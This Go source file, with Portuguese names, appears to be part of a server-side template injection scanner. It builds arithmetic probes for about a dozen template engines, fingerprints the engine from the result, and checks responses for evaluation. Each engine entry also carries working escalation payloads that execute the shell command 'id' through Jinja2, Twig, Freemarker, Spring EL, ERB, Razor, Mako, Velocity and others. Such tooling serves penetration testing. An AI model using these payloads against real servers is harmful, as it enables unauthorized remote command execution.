package main

import (
	"fmt"
	"strings"
)

type motor struct {
	Nome string

	Molde string

	Escalada string
}

var motores = []motor{
	{
		Nome:  "Jinja2 / Twig / Nunjucks / Liquid ({{…}})",
		Molde: "{{%s}}",
		Escalada: "Jinja2: {{cycler.__init__.__globals__.os.popen('id').read()}} · " +
			"Twig: {{['id']|filter('system')}} · confirme o motor antes (ver abaixo)",
	},
	{
		Nome:  "Freemarker / JSP EL / Thymeleaf / Angular ($ {…})",
		Molde: "${%s}",
		Escalada: "Freemarker: ${\"freemarker.template.utility.Execute\"?new()(\"id\")} · " +
			"Thymeleaf: ${T(java.lang.Runtime).getRuntime().exec('id')}",
	},
	{
		Nome:     "Thymeleaf / Spring EL (#{…})",
		Molde:    "#{%s}",
		Escalada: "Spring EL: #{T(java.lang.Runtime).getRuntime().exec('id')}",
	},
	{
		Nome:     "Thymeleaf seletor (*{…})",
		Molde:    "*{%s}",
		Escalada: "mesmo caminho do #{…}: T(java.lang.Runtime)",
	},
	{
		Nome:     "ERB / Ruby (<%= … %>)",
		Molde:    "<%%= %s %%>",
		Escalada: "ERB: <%= `id` %>  (crase é execução em Ruby)",
	},
	{
		Nome:     "Smarty / Handlebars antigo ({…})",
		Molde:    "{%s}",
		Escalada: "Smarty: {system('id')} ou {php}…{/php} nas versões antigas",
	},
	{
		Nome:     "Razor / ASP.NET (@(…))",
		Molde:    "@(%s)",
		Escalada: "Razor: @(System.Diagnostics.Process.Start(\"cmd\",\"/c id\"))",
	},
	{
		Nome:     "Jinja2 dentro de string ($ {{…}})",
		Molde:    "${{%s}}",
		Escalada: "mesma escalada do {{…}}",
	},
	{
		Nome:     "Pebble / Mako (#{…} com @)",
		Molde:    "@{%s}",
		Escalada: "Mako: ${self.module.cache.util.os.system('id')}",
	},
	{
		Nome:     "Velocity (#set($x=…)$x)",
		Molde:    "#set($x=%s)$x",
		Escalada: "Velocity: #set($e=$x.class.forName('java.lang.Runtime').getRuntime().exec('id'))",
	},
	{
		Nome:     "Thymeleaf inline ([[${…}]])",
		Molde:    "[[${%s}]]",
		Escalada: "Thymeleaf: [[${T(java.lang.Runtime).getRuntime().exec('id')}]]",
	},
}

type desempate struct {
	Expr   string
	Quando map[string]string
}

var desempates = map[string]desempate{
	"{{%s}}": {
		Expr: "7*'7'",
		Quando: map[string]string{
			"7777777": "Jinja2 (Python): multiplicou a string",
			"49":      "Twig (PHP) ou Nunjucks: fez coerção numérica",
		},
	},
	"${%s}": {
		Expr: "7*'7'",
		Quando: map[string]string{
			"49": "Freemarker/JSP EL: coerção numérica",
		},
	},
}

type conta struct {
	A, B     int
	Esperado string
}

func (c conta) expr() string { return fmt.Sprintf("%d*%d", c.A, c.B) }

func (m motor) payload(c conta, ini, fim string) string {
	return ini + fmt.Sprintf(m.Molde, c.expr()) + fim
}

func avaliou(corpo string, c conta, ini, fim string) (string, bool) {
	i := strings.Index(corpo, ini)
	if i < 0 {
		return "", false
	}
	resto := corpo[i+len(ini):]
	j := strings.Index(resto, fim)
	if j < 0 || j > 200 {
		return "", false
	}
	return strings.TrimSpace(resto[:j]), true
}

func ecoou(entre string, c conta) bool {
	return strings.Contains(entre, c.expr()) || strings.Contains(entre, "{{") ||
		strings.Contains(entre, "${") || strings.Contains(entre, "<%")
}
